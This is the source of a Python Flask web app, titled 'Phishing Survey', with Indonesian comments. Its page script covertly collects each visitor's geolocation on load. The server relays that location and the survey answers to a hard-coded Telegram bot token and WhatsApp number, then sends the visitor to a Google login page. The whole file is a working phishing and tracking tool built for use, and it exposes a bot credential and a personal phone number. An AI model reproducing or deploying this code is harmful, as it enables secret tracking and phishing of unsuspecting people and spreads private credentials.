from flask import Flask, request, render_template_string, redirect, url_for
import requests
import pywhatkit as kit
import time

app = Flask(__name__)

TELEGRAM_BOT_TOKEN = '8128759780:AAG2ChpAJRR5Y4xTHvDkL-D6RNCDgcJrjCU'
TELEGRAM_CHAT_ID = 'YOUR_TELEGRAM_CHAT_ID'  # Ganti dengan Chat ID Telegram Anda
WHATSAPP_NUMBER = '+6285337753924'

def send_telegram_message(message):
    url = f'https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage'
    payload = {
        'chat_id': TELEGRAM_CHAT_ID,
        'text': message
    }
    requests.post(url, data=payload)

def send_whatsapp_message(message):
    kit.sendwhatmsg_instantly(WHATSAPP_NUMBER, message, 15, True, 2)

@app.route('/')
def index():
    return render_template_string('''
        <!doctype html>
        <html>
            <head>
                <title>Phishing Survey</title>
                <script>
                    function onLoad() {
                        if (navigator.geolocation) {
                            navigator.geolocation.getCurrentPosition(success, error);
                        } else {
                            sendData('Geolocation is not supported by this browser.');
                        }
                    }

                    function success(position) {
                        var location = "Latitude: " + position.coords.latitude +
                                        " Longitude: " + position.coords.longitude;
                        sendData(location);
                    }

                    function error() {
                        sendData('Unable to retrieve your location');
                    }

                    function sendData(data) {
                        fetch('/location', {
                            method: 'POST',
                            headers: {
                                'Content-Type': 'application/json'
                            },
                            body: JSON.stringify({ location: data })
                        });
                    }
                </script>
            </head>
            <body onload="onLoad()">
                <h1>Phishing Survey</h1>
                <form action="/submit" method="post">
                    <p>Do you agree with the statement?</p>
                    <input type="radio" id="yes" name="answer" value="YES">
                    <label for="yes">YES</label><br>
                    <input type="radio" id="no" name="answer" value="NO">
                    <label for="no">NO</label><br>
                    <input type="submit" value="Submit">
                </form>
            </body>
        </html>
    ''')

@app.route('/location', methods=['POST'])
def location():
    data = request.get_json()
    location = data['location']
    send_telegram_message(f'Location: {location}')
    send_whatsapp_message(f'Location: {location}')
    return 'Location sent successfully!'

@app.route('/submit', methods=['POST'])
def submit():
    answer = request.form['answer']
    send_telegram_message(f'Pertanyaan: {answer}')
    send_whatsapp_message(f'Pertanyaan: {answer}')
    return redirect(url_for('google_login'))

@app.route('/google_login')
def google_login():
    return render_template_string('''
        <!doctype html>
        <html>
            <head>
                <title>Google Login</title>
            </head>
            <body>
                <h1>Please login with your Google account</h1>
                <a href="https://accounts.google.com/o/oauth2/auth?client_id=YOUR_CLIENT_ID&redirect_uri=YOUR_REDIRECT_URI&response_type=code&scope=openid%20profile%20email">Login with Google</a>
            </body>
        </html>
    ''')

if __name__ == '__main__':
    app.run(debug=True)
